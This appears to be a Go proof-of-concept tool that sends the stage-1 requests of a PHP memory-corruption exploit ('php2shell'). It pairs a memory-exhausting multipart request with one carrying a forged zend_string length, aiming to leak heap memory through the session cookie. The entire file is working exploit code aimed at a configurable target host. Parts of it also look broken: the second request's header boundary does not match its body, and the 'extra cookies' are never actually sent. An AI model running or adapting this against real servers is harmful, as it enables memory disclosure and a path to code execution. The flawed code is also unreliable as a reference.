// Command dgwspoc sends the php2shell PoC's exact stage-1 request pair
// (1001 tiny fields plus one OOM field, then the session-initialising field
// set with the forged zend_string header) and reports the session cookie the
// worker hands back. A cookie longer than the posted SID means the forged
// length took effect and the leak is live.
package main

import (
	"crypto/tls"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"strings"
	"time"
)

type part struct {
	name     string
	filename string // non-empty makes this a file part
	data     []byte
}

type config struct {
	host     string
	port     int
	plain    bool
	path     string
	timeout  time.Duration
	hugeMB   int
	stage1N  int
	sid      string
	forgeLen uint64
	forgeOff int
	forgeAt  int // field name of the forged part
	forgeLen79 int
	retries  int
	dump     string
	dumpA    string
	verbose  bool
	hex      bool
	bcount   int
	ncookies int
	cookielen int
}

func buildMultipart(parts []part, boundary string) string {
	var b strings.Builder
	for _, p := range parts {
		b.WriteString("--" + boundary + "\r\n")
		if p.filename != "" {
			b.WriteString(fmt.Sprintf("Content-Disposition: form-data; name=\"%s\"; filename=\"%s\"\r\n", p.name, p.filename))
		} else {
			b.WriteString(fmt.Sprintf("Content-Disposition: form-data; name=\"%s\"\r\n", p.name))
		}
		b.WriteString("Content-Type: text/plain\r\n\r\n")
		b.Write(p.data)
		b.WriteString("\r\n")
	}
	b.WriteString("--" + boundary + "--\r\n")
	return b.String()
}

// buildA mirrors Exploit.rotate/stage1's priming request: 1001 one-byte
// fields to exhaust max_input_vars, the session fields, a file part and one
// oversized field that pushes the worker over memory_limit.
func buildA(c config) string {
	parts := make([]part, 0, 1006)
	for i := 0; i < 1001; i++ {
		parts = append(parts, part{name: fmt.Sprintf("p%04d", i), data: []byte("x")})
	}
	parts = append(parts,
		part{name: "PHPSESSID", data: []byte("\x00")},
		part{name: "PHP_SESSION_UPLOAD_PROGRESS", data: []byte("pwn")},
		part{name: "f", filename: "a.txt", data: []byte(strings.Repeat("A", 64))},
		part{name: "big", data: []byte(strings.Repeat("B", c.hugeMB*1024*1024))},
	)
	return buildMultipart(parts, strings.Repeat("S", 17))
}

// buildB mirrors the PoC's leaking request: the session fields first (the
// PHPSESSID value is the string whose header gets forged), stage1N filler
// fields with numeric names, then the forged zend_string.
func buildB(c config) string {
	parts := []part{
		{name: "PHPSESSID", data: []byte(c.sid)},
		{name: "PHP_SESSION_UPLOAD_PROGRESS", data: []byte("pwn")},
	}
	for j := 0; j < c.stage1N; j++ {
		v := fmt.Sprintf("v%04d", j) + strings.Repeat("x", 44)
		if len(v) > 48 {
			v = v[:48]
		}
		parts = append(parts, part{name: fmt.Sprintf("%d", 1000+j), data: []byte(v)})
	}
	forge := []byte(strings.Repeat("A", c.forgeLen79))
	binary.LittleEndian.PutUint64(forge[c.forgeOff:c.forgeOff+8], c.forgeLen)
	if len(forge) > 0x18 {
		forge[0x18] = 'L'
	}
	parts = append(parts, part{name: fmt.Sprintf("%d", c.forgeAt), data: forge})
	return buildMultipart(parts, strings.Repeat("B", 10))
}

// post sends one multipart body over a fresh connection and returns the raw
// response bytes.
func post(c config, body, boundary string) (string, error) {
	var conn net.Conn
	var err error
	addr := net.JoinHostPort(c.host, fmt.Sprint(c.port))
	if c.plain {
		conn, err = net.DialTimeout("tcp", addr, c.timeout)
	} else {
		conn, err = tls.Dial("tcp", addr, &tls.Config{InsecureSkipVerify: true})
	}
	if err != nil {
		return "", err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(c.timeout))
	req := "POST " + c.path + " HTTP/1.1\r\nHost: x\r\n" +
		"Content-Type: multipart/form-data; boundary=" + boundary +
		"\r\nContent-Length: " + fmt.Sprint(len(body)) +
		"\r\nConnection: keep-alive\r\n\r\n" + body
	if _, err := io.WriteString(conn, req); err != nil {
		return "", err
	}
	resp, err := io.ReadAll(io.LimitReader(conn, 1<<24))
	if err != nil && len(resp) == 0 {
		return "", err
	}
	return string(resp), nil
}

// cookie returns the raw Set-Cookie value, before URL decoding.
func cookie(resp string) string {
	i := strings.Index(resp, "Set-Cookie: PHPSESSID=")
	if i < 0 {
		return ""
	}
	rest := resp[i+len("Set-Cookie: PHPSESSID="):]
	if j := strings.IndexAny(rest, ";\r\n"); j >= 0 {
		return rest[:j]
	}
	return rest
}

// extraCookies builds the trailing cookies on B. Each extra cookie is its own
// zend_string in the cookie hash, so the count perturbs which chunk PS(id) reuses.
func extraCookies(c config) string {
	if c.ncookies <= 0 {
		return ""
	}
	parts := make([]string, 0, c.ncookies)
	for i := 0; i < c.ncookies; i++ {
		parts = append(parts, fmt.Sprintf("o%d=%s", i, strings.Repeat("B", c.cookielen)))
	}
	return strings.Join(parts, "; ")
}

func main() {
	c := config{}
	flag.StringVar(&c.host, "host", "127.0.0.1", "target host")
	flag.IntVar(&c.port, "port", 8088, "target port")
	flag.BoolVar(&c.plain, "plain", false, "plain HTTP instead of TLS")
	flag.StringVar(&c.path, "path", "/index.php", "request path")
	flag.DurationVar(&c.timeout, "timeout", 120*time.Second, "per-request timeout")
	flag.IntVar(&c.hugeMB, "huge-mb", 12, "size of the OOM field in MiB")
	flag.IntVar(&c.stage1N, "stage1-n", 841, "B: filler field count")
	flag.StringVar(&c.sid, "sid", "attacksessionid0001", "B: posted PHPSESSID value")
	flag.Uint64Var(&c.forgeLen, "forge-len", 0x1000, "forged zend_string length")
	flag.IntVar(&c.forgeOff, "forge-off", 0x10, "offset of the forged length")
	flag.IntVar(&c.forgeAt, "forge-at", 1999, "B: field name of the forged part")
	flag.IntVar(&c.forgeLen79, "forge-size", 79, "B: forged part value length")
	flag.IntVar(&c.retries, "retries", 3, "A/B pairs to try")
	flag.StringVar(&c.dump, "dump", "", "write the last response here")
	verbose := flag.Bool("v", false, "print the leaked cookie")
	flag.BoolVar(&c.hex, "hex", false, "print the cookie bytes as hex")
	flag.StringVar(&c.dumpA, "dumpA", "", "write the last A response here")
	flag.IntVar(&c.ncookies, "ncookies", 1, "extra cookies to send alongside PHPSESSID on B")
	flag.IntVar(&c.cookielen, "cookielen", 10, "length of each extra cookie value on B")
	flag.IntVar(&c.bcount, "bcount", 1, "B requests to send after each A")
	flag.Parse()
	c.verbose = *verbose

	for attempt := 1; attempt <= c.retries; attempt++ {
		aResp, err := post(c, buildA(c), strings.Repeat("S", 17))
		if err != nil {
			fmt.Printf("attempt %d: A: %v\n", attempt, err)
		} else if c.dumpA != "" {
			_ = os.WriteFile(c.dumpA, []byte(aResp), 0o644)
		}
		time.Sleep(200 * time.Millisecond)
		for k := 1; k <= c.bcount; k++ {
			resp, err := post(c, buildB(c), extraCookies(c))
			if err != nil {
				fmt.Printf("attempt %d b%d: B: %v\n", attempt, k, err)
				continue
			}
			if c.dump != "" {
				_ = os.WriteFile(c.dump, []byte(resp), 0o644)
			}
			cj := cookie(resp)
			status := strings.SplitN(resp, "\r\n", 2)[0]
			fmt.Printf("attempt %d b%d: %s bytes=%d cookie=%d decoded=%d\n",
				attempt, k, status, len(resp), len(cj), len(strings.ReplaceAll(cj, "%", "")))
			if c.hex {
				fmt.Printf("hex: %x\n", cj)
			}
			if len(cj) != 32 && len(cj) != len(c.sid) && cj != "" {
				if c.verbose {
					fmt.Printf("cookie: %s\n", cj)
				}
				fmt.Println("LEAK")
				return
			}
		}
	}
}
